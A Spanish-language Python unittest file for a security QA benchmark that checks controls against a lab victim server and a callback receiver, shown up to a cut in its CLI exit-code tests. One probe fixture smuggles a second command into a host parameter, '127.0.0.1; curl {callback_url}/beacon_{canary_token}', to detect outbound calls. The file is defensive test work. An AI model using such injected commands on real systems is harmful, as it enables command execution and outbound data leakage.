"""
================================================================================
 PRUEBAS AUTOMATIZADAS DEL BANCO DE QA Y VALIDACIÓN DE CONTROLES (MÓDULO 6)
================================================================================
 Cubre:
 - Validación de esquemas y modelos (TestCaseDef, ProbeDef, QAPassCriteria)
 - Mapeo a Finding de Módulo 5 (to_finding) para todos los estados y niveles
 - Exportación JSON del consolidado (BenchmarkSummary)
 - Carga y descubrimiento declarativo del catálogo JSON
 - Sustitución recursiva de plantillas ({canary_token}, {callback_url})
 - Evaluación de sondas, agregación por caso y métricas, sin red
 - Consulta OAST al receptor (encontrado / no encontrado / receptor ilegible)
   con ventana de espera configurable
 - Booleanos estrictos del catálogo, ids duplicados y errores de carga
 - Conformidad N/A cuando no hay casos evaluables
 - CLI run_benchmark.py (códigos de salida, casos inexistentes, consola no UTF-8)
 - Integración end-to-end con victim_server y receiver (se omite si no están)

 Variables de entorno de integración:
   QA_VICTIM_URL    (por defecto http://localhost:8080)
   QA_RECEIVER_URL  (por defecto http://127.0.0.1:8888)
   QA_CALLBACK_URL  receptor visto desde la víctima (por defecto = QA_RECEIVER_URL;
                    con docker-compose: http://10.10.10.100:8888)
   QA_L4_EXPECTED   estado esperado del caso L4 (por defecto CONTROL_FALLIDO,
                    porque /ping todavía concatena comandos)
================================================================================
"""

import glob
import io
import json
import os
import re
import sys
import tempfile
import unittest
import urllib.request
from contextlib import redirect_stderr, redirect_stdout
from types import SimpleNamespace
from unittest import mock

from qa_agent.benchmarks.schema import (
    ProbeDef,
    TestCaseDef,
    AttemptLog,
    TestCaseResult,
    BenchmarkSummary,
    STATUS_CONTROL_EFECTIVO,
    STATUS_CONTROL_FALLIDO,
    STATUS_ERROR,
    STATUS_OMITIDO,
)
from qa_agent.benchmarks.evaluator import BenchmarkRunner


VICTIM_URL = os.environ.get("QA_VICTIM_URL", "http://localhost:8080").rstrip("/")
RECEIVER_URL = os.environ.get("QA_RECEIVER_URL", "http://127.0.0.1:8888").rstrip("/")
CALLBACK_URL = os.environ.get("QA_CALLBACK_URL", RECEIVER_URL).rstrip("/")
L4_EXPECTED = os.environ.get("QA_L4_EXPECTED", STATUS_CONTROL_FALLIDO)

CATALOG_DIR = os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "benchmarks", "catalog"
)


# ------------------------------------------------------------------------------
# Utilidades de prueba (sin red)
# ------------------------------------------------------------------------------

def make_case(criteria=None, probes=None, level=3, case_id="TC-X", **extra) -> TestCaseDef:
    d = {
        "id": case_id,
        "name": f"Caso {case_id}",
        "validation_level": level,
        "endpoint": "/x",
        "rule_to_verify": "regla",
        "qa_pass_criteria": criteria or {},
        "probes": probes or [{"probe_id": "p1", "description": "sonda 1"}],
    }
    d.update(extra)
    return TestCaseDef.from_dict(d)


def make_result(case_id="C1", level=1, status=STATUS_CONTROL_EFECTIVO, **extra) -> TestCaseResult:
    return TestCaseResult(
        case_id=case_id,
        name=f"N-{case_id}",
        validation_level=level,
        endpoint=f"/{case_id}",
        rule_to_verify=f"R-{case_id}",
        overall_status=status,
        attempts_used=1,
        iteration_limit=3,
        defect_count=1 if status == STATUS_CONTROL_FALLIDO else 0,
        **extra,
    )


def make_log(status, probe_id="p", note="nota") -> AttemptLog:
    return AttemptLog(
        probe_id=probe_id, description="d", http_status=200,
        elapsed_ms=1.0, control_status=status, note=note,
    )


class FakeResponse:
    def __init__(self, status_code=200, text="", elapsed_ms=1.5):
        self.status_code = status_code
        self.text = text
        self.elapsed_ms = elapsed_ms


class FakeClient:
    """Sustituto de SecurityQAClient: registra la petición y devuelve una respuesta fija."""

    def __init__(self, response=None, exc=None):
        self.response = response or FakeResponse()
        self.exc = exc
        self.calls = []

    def request(self, **kwargs):
        self.calls.append(kwargs)
        if self.exc:
            raise self.exc
        return self.response


def urlopen_returning(body: bytes):
    cm = mock.MagicMock()
    cm.__enter__.return_value.read.return_value = body
    cm.__enter__.return_value.status = 200
    return cm


class _TempDirMixin:
    def make_tmpdir(self) -> str:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        return tmp.name

    def offline_runner(self, **kwargs) -> BenchmarkRunner:
        """Runner sin catálogo real (carpeta vacía) para no acoplar el test al catálogo."""
        return BenchmarkRunner(catalog_dir=self.make_tmpdir(), **kwargs)


# ------------------------------------------------------------------------------
# 1. Esquema y modelos
# ------------------------------------------------------------------------------

class TestBenchmarkSchema(_TempDirMixin, unittest.TestCase):
    """Pruebas unitarias para los esquemas y validadores de datos."""

    def test_probe_def_validation(self):
        p_dict = {
            "probe_id": "probe_01",
            "description": "Prueba de delimitador",
            "method": "POST",
            "params": {"q": "test"},
            "requires_canary": True,
            "canary_format": "audit_{id}",
        }
        probe = ProbeDef.from_dict(p_dict)
        self.assertEqual(probe.probe_id, "probe_01")
        self.assertEqual(probe.method, "POST")
        self.assertTrue(probe.requires_canary)
        self.assertEqual(probe.to_dict()["canary_format"], "audit_{id}")

    def test_probe_def_defaults(self):
        probe = ProbeDef.from_dict({"probe_id": 7})
        self.assertEqual(probe.probe_id, "7")
        self.assertEqual(probe.description, "")
        self.assertIsNone(probe.method)
        self.assertFalse(probe.requires_canary)
        self.assertEqual(probe.canary_format, "audit_{id}")

    def test_probe_def_missing_id_raises(self):
        with self.assertRaises(ValueError):
            ProbeDef.from_dict({"description": "sin id"})

    def test_probe_def_requires_canary_string_false(self):
        # bool("false") es True: el esquema tiene que interpretar el texto.
        probe = ProbeDef.from_dict({"probe_id": "p", "requires_canary": "false"})
        self.assertFalse(probe.requires_canary)

    def test_probe_def_boolean_variants(self):
        for raw, expected in [(True, True), (False, False), (1, True), (0, False),
                              ("true", True), ("True", True), ("si", True), ("1", True),
                              ("no", False), ("0", False), ("FALSE", False)]:
            with self.subTest(raw=raw):
                probe = ProbeDef.from_dict({"probe_id": "p", "requires_canary": raw})
                self.assertIs(probe.requires_canary, expected)

    def test_invalid_boolean_raises(self):
        for raw in ["quizas", 2, None, [], {}]:
            with self.subTest(raw=raw):
                with self.assertRaises(ValueError):
                    ProbeDef.from_dict({"probe_id": "p", "requires_canary": raw})
        with self.assertRaises(ValueError):
            make_case(criteria={"disallow_receiver_canary": "a veces"})

    def test_criteria_disallow_canary_string_false(self):
        case = make_case(criteria={"disallow_receiver_canary": "false"})
        self.assertFalse(case.qa_pass_criteria.disallow_receiver_canary)

    def test_test_case_def_validation_success(self):
        case = make_case(
            criteria={"expected_http_status": [400], "forbidden_content_patterns": ["error_interno"]},
            case_id="TC-TEST-01",
            http_method="post",
            verification_source="receiver_log",
        )
        self.assertEqual(case.id, "TC-TEST-01")
        self.assertEqual(case.validation_level, 3)
        self.assertEqual(len(case.probes), 1)
        self.assertEqual(case.qa_pass_criteria.expected_http_status, [400])
        self.assertEqual(case.http_method, "POST")
        self.assertEqual(case.verification_source, "RECEIVER_LOG")
        self.assertEqual(case.iteration_limit, 5)

    def test_test_case_def_level_boundaries(self):
        for level in (1, 5):
            with self.subTest(level=level):
                self.assertEqual(make_case(level=level).validation_level, level)
        for level in (0, 6, 99, -1):
            with self.subTest(level=level):
                with self.assertRaises(ValueError):
                    make_case(level=level)

    def test_test_case_def_missing_required_field_raises(self):
        base = make_case().to_dict()
        for field_name in ["id", "name", "validation_level", "endpoint", "rule_to_verify", "probes"]:
            with self.subTest(field=field_name):
                d = dict(base)
                d.pop(field_name)
                with self.assertRaises(ValueError):
                    TestCaseDef.from_dict(d)

    def test_test_case_def_empty_probes_raises(self):
        d = make_case().to_dict()
        d["probes"] = []
        with self.assertRaises(ValueError):
            TestCaseDef.from_dict(d)

    def test_to_finding_maps_every_status_and_level(self):
        expected_status = {
            STATUS_CONTROL_EFECTIVO: "OK",
            STATUS_CONTROL_FALLIDO: "VULNERABLE",
            STATUS_ERROR: "ERROR",
            STATUS_OMITIDO: "INFO",
        }
        expected_severity = {1: "CRÍTICO", 2: "ALTO", 3: "ALTO", 4: "CRÍTICO", 5: "CRÍTICO"}
        for level, severity in expected_severity.items():
            for status, mapped in expected_status.items():
                with self.subTest(level=level, status=status):
                    res = make_result(case_id=f"TC-{level}", level=level, status=status, cwe="CWE-306")
                    f = res.to_finding()
                    self.assertEqual(f["status"], mapped)
                    self.assertEqual(f["severity"], severity)
                    self.assertEqual(f["category"], f"QA_BENCHMARK_L{level}")
                    self.assertEqual(f["title"], f"[L{level}] N-TC-{level}")
                    self.assertEqual(f["check_id"], f"TC-{level}")
                    self.assertEqual(f["cwe"], "CWE-306")
                    self.assertEqual(f["target"], f"/TC-{level}")

    def test_to_finding_unknown_level_and_status_fallbacks(self):
        f = make_result(level=9, status="ESTADO_RARO").to_finding()
        self.assertEqual(f["severity"], "MEDIO")
        self.assertEqual(f["status"], "INFO")

    def test_benchmark_summary_export_json(self):
        r1 = make_result("C1", level=1, status=STATUS_CONTROL_EFECTIVO)
        r2 = make_result("C2", level=2, status=STATUS_CONTROL_FALLIDO)
        summary = BenchmarkSummary(
            total_cases=2,
            effective_controls=1,
            failed_controls=1,
            error_cases=0,
            compliance_rate=200.0 / 3.0,  # 66.666...
            by_level={
                1: {"total": 1, "effective": 1, "failed": 0, "compliance_rate": 100.0},
                2: {"total": 1, "effective": 0, "failed": 1, "compliance_rate": 0.0},
            },
            results=[r1, r2],
        )
        out_path = os.path.join(self.make_tmpdir(), "benchmark.json")
        summary.export_json(out_path)
        with open(out_path, "r", encoding="utf-8") as f:
            loaded = json.load(f)

        self.assertEqual(loaded["total_cases"], 2)
        self.assertEqual(loaded["compliance_rate"], 66.67)
        # JSON convierte las claves enteras de by_level en texto
        self.assertEqual(set(loaded["by_level"].keys()), {"1", "2"})
        self.assertEqual([r["case_id"] for r in loaded["results"]], ["C1", "C2"])
        with open(out_path, "r", encoding="utf-8") as f:
            self.assertNotIn("\\u", f.read())  # ensure_ascii=False
        self.assertEqual(loaded["catalog_errors"], [])

    def test_benchmark_summary_without_evaluable_cases(self):
        summary = BenchmarkSummary(1, 0, 0, 1, None, {}, [], catalog_errors=["x.json: roto"])
        data = summary.to_dict()
        self.assertIsNone(data["compliance_rate"])
        self.assertEqual(data["catalog_errors"], ["x.json: roto"])


# ------------------------------------------------------------------------------
# 2. Runner y catálogo (sin red)
# ------------------------------------------------------------------------------

class TestBenchmarkCatalog(_TempDirMixin, unittest.TestCase):
    """Carga del catálogo declarativo."""

    def write_case(self, folder, filename, content):
        with open(os.path.join(folder, filename), "w", encoding="utf-8") as f:
            f.write(content if isinstance(content, str) else json.dumps(content))

    def test_standard_catalog_loads_every_file(self):
        json_files = glob.glob(os.path.join(CATALOG_DIR, "*.json"))
        with redirect_stdout(io.StringIO()) as out:
            runner = BenchmarkRunner()
        self.assertEqual(out.getvalue(), "", f"Advertencias al cargar el catálogo: {out.getvalue()}")
        self.assertEqual(len(runner.cases), len(json_files))
        ids = [c.id for c in runner.cases]
        self.assertEqual(len(ids), len(set(ids)), "IDs de caso duplicados en el catálogo")
        levels = {c.validation_level for c in runner.cases}
        self.assertTrue({1, 2, 3, 4, 5}.issubset(levels), f"Niveles presentes: {levels}")

    def test_load_catalog_skips_invalid_and_sorts(self):
        folder = self.make_tmpdir()
        self.write_case(folder, "a.json", make_case(level=3, case_id="TC-B").to_dict())
        self.write_case(folder, "b.json", make_case(level=1, case_id="TC-Z").to_dict())
        self.write_case(folder, "c.json", make_case(level=3, case_id="TC-A").to_dict())
        self.write_case(folder, "roto.json", "{ esto no es json")
        self.write_case(folder, "nivel.json", {**make_case().to_dict(), "validation_level": 7})
        self.write_case(folder, "ignorado.txt", "no es json")

        with redirect_stdout(io.StringIO()) as out:
            runner = BenchmarkRunner(catalog_dir=folder)

        self.assertEqual([c.id for c in runner.cases], ["TC-Z", "TC-A", "TC-B"])
        self.assertIn("roto.json", out.getvalue())
        self.assertIn("nivel.json", out.getvalue())
        self.assertEqual(len(runner.load_errors), 2)
        self.assertTrue(runner.load_errors[0].startswith("nivel.json: "))
        self.assertTrue(runner.load_errors[1].startswith("roto.json: "))

    def test_duplicate_case_id_is_load_error(self):
        folder = self.make_tmpdir()
        self.write_case(folder, "a.json", make_case(case_id="TC-DUP", level=1).to_dict())
        self.write_case(folder, "b.json", make_case(case_id="TC-DUP", level=2).to_dict())
        with redirect_stdout(io.StringIO()):
            runner = BenchmarkRunner(catalog_dir=folder)
        self.assertEqual([(c.id, c.validation_level) for c in runner.cases], [("TC-DUP", 1)])
        self.assertEqual(len(runner.load_errors), 1)
        self.assertIn("b.json", runner.load_errors[0])
        self.assertIn("duplicado", runner.load_errors[0])

    def test_reload_clears_previous_errors(self):
        folder = self.make_tmpdir()
        self.write_case(folder, "roto.json", "{")
        with redirect_stdout(io.StringIO()):
            runner = BenchmarkRunner(catalog_dir=folder)
        self.assertEqual(len(runner.load_errors), 1)
        runner.load_catalog(self.make_tmpdir())
        self.assertEqual(runner.load_errors, [])

    def test_missing_catalog_dir_gives_no_cases(self):
        runner = BenchmarkRunner(catalog_dir=os.path.join(self.make_tmpdir(), "no_existe"))
        self.assertEqual(runner.cases, [])


class TestBenchmarkTemplates(_TempDirMixin, unittest.TestCase):
    """Sustitución recursiva de plantillas."""

    def setUp(self):
        self.runner = self.offline_runner()

    def test_replace_canary_recursive_nested(self):
        data = {
            "cmd": "curl http://test/{canary_token}",
            "nested": ["item1", "{canary_token}_suffix", {"deep": ["{canary_token}"]}],
            "twice": "{canary_token}-{canary_token}",
            "{canary_token}": "clave",
            "number": 123,
            "none": None,
        }
        original = json.loads(json.dumps(data))
        res = self.runner._replace_canary_recursive(data, "audit_abc123")

        self.assertEqual(res["cmd"], "curl http://test/audit_abc123")
        self.assertEqual(res["nested"][1], "audit_abc123_suffix")
        self.assertEqual(res["nested"][2]["deep"][0], "audit_abc123")
        self.assertEqual(res["twice"], "audit_abc123-audit_abc123")
        self.assertIn("{canary_token}", res)  # las claves no se tocan
        self.assertEqual(res["number"], 123)
        self.assertIsNone(res["none"])
        self.assertEqual(data, original, "La entrada no debe mutarse")

    def test_default_callback_url_is_receiver_url(self):
        runner = self.offline_runner(receiver_url="http://127.0.0.1:8888/")
        self.assertEqual(runner.callback_url, "http://127.0.0.1:8888")
        runner = self.offline_runner(callback_url="http://10.10.10.100:8888/")
        self.assertEqual(runner.callback_url, "http://10.10.10.100:8888")

    def test_l4_catalog_case_uses_callback_template(self):
        with redirect_stdout(io.StringIO()):
            runner = BenchmarkRunner()
        l4 = [c for c in runner.cases if c.id == "TC-L4-PING-NETWORK-ISOLATION"]
        self.assertEqual(len(l4), 1)
        host = l4[0].probes[0].params["host"]
        self.assertIn("{callback_url}", host)
        self.assertIn("{canary_token}", host)
        self.assertNotIn("127.0.0.1:8888", host)


class TestExecuteProbe(_TempDirMixin, unittest.TestCase):
    """Evaluación de una sonda contra los criterios QA, con cliente falso."""

    def setUp(self):
        self.runner = self.offline_runner(callback_url="http://10.10.10.100:8888")

    def run_probe(self, case, response=None, exc=None):
        client = FakeClient(response=response, exc=exc)
        log = self.runner.execute_probe(client, case, case.probes[0])
        return log, client

    def test_expected_status_matches(self):
        case = make_case(criteria={"expected_http_status": [401, 403]})
        log, client = self.run_probe(case, FakeResponse(403, "no"))
        self.assertEqual(log.control_status, STATUS_CONTROL_EFECTIVO)
        self.assertEqual(log.http_status, 403)
        self.assertFalse(client.calls[0]["allow_redirects"])
        self.assertFalse(client.calls[0]["auto_csrf"])

    def test_unexpected_status_is_defect(self):
        case = make_case(criteria={"expected_http_status": [401, 403]})
        log, _ = self.run_probe(case, FakeResponse(200, "datos"))
        self.assertEqual(log.control_status, STATUS_CONTROL_FALLIDO)
        self.assertIn("200", log.note)

    def test_forbidden_pattern_is_defect_with_snippet(self):
        case = make_case(criteria={"forbidden_content_patterns": ["sqlite3.OperationalError"]})
        log, _ = self.run_probe(case, FakeResponse(500, "xx sqlite3.OperationalError: near yy"))
        self.assertEqual(log.control_status, STATUS_CONTROL_FALLIDO)
        self.assertIn("sqlite3.OperationalError", log.evidence)

    def test_forbidden_json_field_in_list(self):
        case = make_case(criteria={"forbidden_json_fields": ["password"]})
        body = json.dumps([{"id": 1}, {"id": 2, "password": "x"}])
        log, _ = self.run_probe(case, FakeResponse(200, body))
        self.assertEqual(log.control_status, STATUS_CONTROL_FALLIDO)
        self.assertIn("password", log.note)

    def test_forbidden_json_field_nested(self):
        case = make_case(criteria={"forbidden_json_fields": ["password", "token"]})
        body = json.dumps({"data": {"users": [{"id": 1}, {"id": 2, "password": "x"}]}})
        log, _ = self.run_probe(case, FakeResponse(200, body))
        self.assertEqual(log.control_status, STATUS_CONTROL_FALLIDO)
        self.assertIn("'password'", log.note)
        self.assertNotIn("'token'", log.note)
        self.assertIn("$.data.users[1]", log.evidence)

    def test_forbidden_json_field_reported_once_per_field(self):
        case = make_case(criteria={"forbidden_json_fields": ["password"]})
        body = json.dumps([{"password": "a"}, {"password": "b"}])
        log, _ = self.run_probe(case, FakeResponse(200, body))
        self.assertEqual(log.note.count("'password'"), 1)

    def test_forbidden_json_field_absent_is_effective(self):
        case = make_case(criteria={"forbidden_json_fields": ["password"]})
        body = json.dumps({"data": [{"id": 1, "name": "password"}]})  # como valor, no como clave
        log, _ = self.run_probe(case, FakeResponse(200, body))
        self.assertEqual(log.control_status, STATUS_CONTROL_EFECTIVO)

    def test_forbidden_json_field_ignored_when_body_not_json(self):
        case = make_case(criteria={"forbidden_json_fields": ["password"]})
        log, _ = self.run_probe(case, FakeResponse(200, "<html>password</html>"))
        self.assertEqual(log.control_status, STATUS_CONTROL_EFECTIVO)

    def test_required_pattern_missing_is_defect(self):
        case = make_case(criteria={"required_content_patterns": ["Invalid host"]})
        log, _ = self.run_probe(case, FakeResponse(400, "otra cosa"))
        self.assertEqual(log.control_status, STATUS_CONTROL_FALLIDO)
        self.assertIn("Invalid host", log.note)

    def test_client_exception_is_execution_error(self):
        case = make_case(criteria={"expected_http_status": [400]})
        log, _ = self.run_probe(case, exc=ConnectionError("refused"))
        self.assertEqual(log.control_status, STATUS_ERROR)
        self.assertIsNone(log.http_status)
        self.assertIn("refused", log.note)

    def test_cookies_and_upload_are_sent(self):
        case = make_case(probes=[{
            "probe_id": "p1",
            "cookies": {"a": "1", "b": "2"},
            "upload_file": {"filename": "x.php", "content": "<?php ?>", "mime": "text/plain"},
        }])
        _, client = self.run_probe(case)
        call = client.calls[0]
        self.assertEqual(call["headers"]["Cookie"], "a=1; b=2")
        self.assertEqual(call["files"], {"file": ("x.php", b"<?php ?>", "text/plain")})

    def oast_case(self):
        return make_case(
            level=4,
            criteria={"disallow_receiver_canary": True},
            probes=[{
                "probe_id": "p_oast",
                "requires_canary": True,
                "canary_format": "audit_l4_{id}",
                "params": {"host": "127.0.0.1; curl {callback_url}/beacon_{canary_token}"},
                "headers": {"X-Trace": "{canary_token}"},
            }],
        )

    def test_canary_and_callback_are_substituted(self):
        with mock.patch.object(self.runner, "is_receiver_available", return_value=True), \
             mock.patch.object(self.runner, "check_receiver_canary", return_value=False):
            log, client = self.run_probe(self.oast_case())

        token = log.canary_token
        self.assertRegex(token, r"^audit_l4_[0-9a-f]{8}$")
        call = client.calls[0]
        self.assertEqual(
            call["params"]["host"],
            f"127.0.0.1; curl http://10.10.10.100:8888/beacon_{token}",
        )
        self.assertEqual(call["headers"]["X-Trace"], token)

    def test_oast_canary_received_is_defect(self):
        with mock.patch.object(self.runner, "is_receiver_available", return_value=True), \
             mock.patch.object(self.runner, "check_receiver_canary", return_value=True):
            log, _ = self.run_probe(self.oast_case())
        self.assertEqual(log.control_status, STATUS_CONTROL_FALLIDO)
        self.assertIn(log.canary_token, log.evidence)

    def test_oast_canary_not_received_is_effective(self):
        with mock.patch.object(self.runner, "is_receiver_available", return_value=True), \
             mock.patch.object(self.runner, "check_receiver_canary", return_value=False):
            log, _ = self.run_probe(self.oast_case())
        self.assertEqual(log.control_status, STATUS_CONTROL_EFECTIVO)

    def test_oast_receiver_unavailable_is_error(self):
        with mock.patch.object(self.runner, "is_receiver_available", return_value=False), \
             mock.patch.object(self.runner, "check_receiver_canary") as check:
            log, _ = self.run_probe(self.oast_case())
        self.assertEqual(log.control_status, STATUS_ERROR)
        check.assert_not_called()

    def test_oast_receiver_unreadable_is_error_not_effective(self):
        with mock.patch.object(self.runner, "is_receiver_available", return_value=True), \
             mock.patch.object(self.runner, "check_receiver_canary", return_value=None):
            log, _ = self.run_probe(self.oast_case())
        self.assertEqual(log.control_status, STATUS_ERROR)


class TestCheckReceiverCanary(_TempDirMixin, unittest.TestCase):
    """Consulta del receptor con urlopen y sleep simulados."""

    def setUp(self):
        self.runner = self.offline_runner()
        sleep_patch = mock.patch("qa_agent.benchmarks.evaluator.time.sleep")
        self.sleep = sleep_patch.start()
        self.addCleanup(sleep_patch.stop)

    def test_found(self):
        with mock.patch("urllib.request.urlopen", return_value=urlopen_returning(b'{"raw": "/beacon_audit_x1"}')):
            self.assertIs(self.runner.check_receiver_canary("audit_x1"), True)
        self.sleep.assert_not_called()

    def test_not_found_after_whole_window(self):
        with mock.patch("urllib.request.urlopen", return_value=urlopen_returning(b'{"raw": []}')) as uo:
            self.assertIs(self.runner.check_receiver_canary("audit_x1", wait=1.0, interval=0.5), False)
        self.assertEqual(uo.call_count, 3)  # t=0, 0.5, 1.0
        self.assertEqual(self.sleep.call_count, 2)  # sin espera después del último intento
        self.assertEqual(sum(c.args[0] for c in self.sleep.call_args_list), 1.0)

    def test_default_window_outlasts_l4_curl_timeout(self):
        # La sonda L4 usa "curl -m 2": la espera por defecto tiene que cubrir esos
        # 2 s con margen, o un callback tardío se informa como control efectivo.
        with mock.patch("urllib.request.urlopen", return_value=urlopen_returning(b"{}")):
            self.assertIs(self.runner.check_receiver_canary("audit_x1"), False)
        waited = sum(c.args[0] for c in self.sleep.call_args_list)
        self.assertGreaterEqual(waited, 3.0)
        with open(os.path.join(CATALOG_DIR, "L4_TC01_ping_outbound_network_isolation.json"),
                  encoding="utf-8") as f:
            host = json.load(f)["probes"][0]["params"]["host"]
        curl_timeout = float(re.search(r"-m\s+(\d+(?:\.\d+)?)", host).group(1))
        self.assertGreater(waited, curl_timeout)

    def test_late_callback_is_detected(self):
        # El canario aparece recién en la quinta lectura (2 s después del envío)
        side = [urlopen_returning(b"{}")] * 4 + [urlopen_returning(b"/beacon_audit_x1")]
        with mock.patch("urllib.request.urlopen", side_effect=side) as uo:
            self.assertIs(self.runner.check_receiver_canary("audit_x1"), True)
        self.assertEqual(uo.call_count, 5)

    def test_zero_wait_reads_once(self):
        with mock.patch("urllib.request.urlopen", return_value=urlopen_returning(b"{}")) as uo:
            self.assertIs(self.runner.check_receiver_canary("audit_x1", wait=0), False)
        self.assertEqual(uo.call_count, 1)
        self.sleep.assert_not_called()

    def test_window_comes_from_runner_config(self):
        runner = self.offline_runner(oast_wait=1.5, oast_interval=0.5)
        with mock.patch("urllib.request.urlopen", return_value=urlopen_returning(b"{}")) as uo:
            runner.check_receiver_canary("audit_x1")
        self.assertEqual(uo.call_count, 4)

    def test_invalid_window_config_raises(self):
        with self.assertRaises(ValueError):
            self.offline_runner(oast_wait=-1)
        with self.assertRaises(ValueError):
            self.offline_runner(oast_interval=0)
        with self.assertRaises(ValueError):
            self.runner.check_receiver_canary("audit_x1", interval=0)

    def test_unreadable_receiver_returns_none(self):
        with mock.patch("urllib.request.urlopen", side_effect=OSError("down")):
            self.assertIsNone(self.runner.check_receiver_canary("audit_x1", wait=0.5, interval=0.5))

    def test_one_failed_read_then_not_found_is_false(self):
        side = [OSError("blip"), urlopen_returning(b"{}")]
        with mock.patch("urllib.request.urlopen", side_effect=side):
            self.assertIs(self.runner.check_receiver_canary("audit_x1", wait=0.5, interval=0.5), False)


class TestRunCase(_TempDirMixin, unittest.TestCase):
    """Agregación de sondas en el resultado de un caso."""

    def setUp(self):
        self.runner = self.offline_runner()
        self.case = make_case(probes=[{"probe_id": f"p{i}"} for i in range(3)], iteration_limit=5)

    def run_with(self, statuses, case=None):
        case = case or self.case
        logs = [make_log(s, probe_id=f"p{i}", note=f"nota {i}") for i, s in enumerate(statuses)]
        with mock.patch.object(self.runner, "execute_probe", side_effect=logs):
            return self.runner.run_case(FakeClient(), case)

    def test_all_effective(self):
        res = self.run_with([STATUS_CONTROL_EFECTIVO] * 3)
        self.assertEqual(res.overall_status, STATUS_CONTROL_EFECTIVO)
        self.assertEqual(res.attempts_used, 3)
        self.assertEqual(res.defect_count, 0)

    def test_any_defect_fails_case(self):
        res = self.run_with([STATUS_CONTROL_EFECTIVO, STATUS_CONTROL_FALLIDO, STATUS_ERROR])
        self.assertEqual(res.overall_status, STATUS_CONTROL_FALLIDO)
        self.assertEqual(res.defect_count, 1)
        self.assertIn("[p1] nota 1", res.summary_evidence)

    def test_all_errors_is_error(self):
        res = self.run_with([STATUS_ERROR] * 3)
        self.assertEqual(res.overall_status, STATUS_ERROR)
        self.assertIn("nota 0", res.summary_evidence)

    def test_partial_errors_are_not_effective(self):
        # Sin defectos pero con una sonda sin ejecutar: la evidencia está incompleta
        res = self.run_with([STATUS_CONTROL_EFECTIVO, STATUS_ERROR, STATUS_CONTROL_EFECTIVO])
        self.assertEqual(res.overall_status, STATUS_ERROR)
        self.assertIn("1 de 3", res.summary_evidence)
        self.assertIn("[p1] nota 1", res.summary_evidence)
        self.assertNotIn("nota 0", res.summary_evidence)

    def test_iteration_limit_truncates_probes(self):
        case = make_case(probes=[{"probe_id": f"p{i}"} for i in range(3)], iteration_limit=2)
        res = self.run_with([STATUS_CONTROL_EFECTIVO] * 2, case=case)
        self.assertEqual(res.attempts_used, 2)
        self.assertEqual(res.iteration_limit, 2)


class TestRunAndReport(_TempDirMixin, unittest.TestCase):
    """Métricas globales, por nivel, filtros y conversión a AuditReport."""

    def setUp(self):
        self.runner = self.offline_runner()
        self.runner.cases = [
            make_case(case_id="A", level=1),
            make_case(case_id="B", level=1),
            make_case(case_id="C", level=2),
            make_case(case_id="D", level=4),
        ]
        self.statuses = {
            "A": STATUS_CONTROL_EFECTIVO,
            "B": STATUS_CONTROL_FALLIDO,
            "C": STATUS_CONTROL_EFECTIVO,
            "D": STATUS_ERROR,
        }
        client_patch = mock.patch("qa_agent.benchmarks.evaluator.SecurityQAClient")
        client_patch.start()
        self.addCleanup(client_patch.stop)

    def fake_run_case(self, client, case):
        return make_result(case.id, level=case.validation_level, status=self.statuses[case.id])

    def run_runner(self, **kwargs):
        with mock.patch.object(self.runner, "run_case", side_effect=self.fake_run_case):
            return self.runner.run(**kwargs)

    def test_compliance_excludes_errors(self):
        summary = self.run_runner()
        self.assertEqual(summary.total_cases, 4)
        self.assertEqual(summary.effective_controls, 2)
        self.assertEqual(summary.failed_controls, 1)
        self.assertEqual(summary.error_cases, 1)
        self.assertAlmostEqual(summary.compliance_rate, 200.0 / 3.0)

    def test_by_level_has_all_levels(self):
        by_level = self.run_runner().by_level
        self.assertEqual(set(by_level.keys()), {1, 2, 3, 4, 5})
        self.assertEqual(by_level[1], {"total": 2, "effective": 1, "failed": 1, "errors": 0, "compliance_rate": 50.0})
        self.assertEqual(by_level[3]["total"], 0)
        self.assertIsNone(by_level[3]["compliance_rate"])
        self.assertEqual(by_level[4]["errors"], 1)
        self.assertIsNone(by_level[4]["compliance_rate"])  # solo errores: no evaluable

    def test_filters(self):
        self.assertEqual([r.case_id for r in self.run_runner(levels=[1]).results], ["A", "B"])
        self.assertEqual([r.case_id for r in self.run_runner(case_ids=["C"]).results], ["C"])
        empty = self.run_runner(levels=[3])
        self.assertEqual(empty.total_cases, 0)
        self.assertIsNone(empty.compliance_rate)

    def test_only_errors_gives_no_compliance(self):
        self.assertIsNone(self.run_runner(levels=[4]).compliance_rate)

    def test_catalog_errors_reach_summary(self):
        self.runner.load_errors = ["roto.json: Expecting value"]
        self.assertEqual(self.run_runner().catalog_errors, ["roto.json: Expecting value"])

    def test_console_summary_prints_na(self):
        with redirect_stdout(io.StringIO()) as out:
            self.runner.print_console_summary(self.run_runner(levels=[3]))
        self.assertIn("Tasa de conformidad : N/A", out.getvalue())

    def test_to_audit_report_conversion(self):
        summary = self.run_runner()
        report = self.runner.to_audit_report(summary)
        self.assertEqual(report.target, self.runner.base_url)
        self.assertEqual([s.scenario_id for s in report.scenario_results], ["A", "B", "C", "D"])
        statuses = {s.scenario_id: s.findings[0].status for s in report.scenario_results}
        self.assertEqual(statuses, {"A": "OK", "B": "VULNERABLE", "C": "OK", "D": "ERROR"})
        for s in report.scenario_results:
            self.assertEqual(len(s.findings), 1)
            self.assertEqual(s.findings[0].target, f"/{s.scenario_id}")

    def test_to_audit_report_empty(self):
        report = self.runner.to_audit_report(self.run_runner(levels=[3]))
        self.assertEqual(report.scenario_results, [])


class TestRunBenchmarkCli(_TempDirMixin, unittest.TestCase):
    """CLI run_benchmark.py sin red."""

    def setUp(self):
        from qa_agent import run_benchmark
        self.cli = run_benchmark

    def call_main(self, argv):
        with mock.patch.object(sys, "argv", ["run_benchmark.py", *argv]), \
             redirect_stdout(io.StringIO()) as out, redirect_stderr(io.StringIO()) as err:
            code = self.cli.main()
        return code, out.getvalue(), err.getvalue()

    def run_with_summary(self, summary, argv=(), case_ids=("TC-1",)):
        with mock.patch.object(self.cli, "BenchmarkRunner") as runner_cls:
            runner_cls.return_value.cases = [SimpleNamespace(id=cid) for cid in case_ids]
            runner_cls.return_value.run.return_value = summary
            code, out, err = self.call_main(["--quiet", *argv])
        return code, out, err, runner_cls

    def test_empty_catalog_returns_2(self):
        code, _, err = self.call_main(["--catalog", self.make_tmpdir(), "--quiet"])
        self.assertEqual(code, 2)
        self.assertIn("No se encontraron casos", err)

    def test_exit_codes(self):
        cases = [
            ("todo efectivo", BenchmarkSummary(2, 2, 0, 0, 100.0, {}, []), 0),
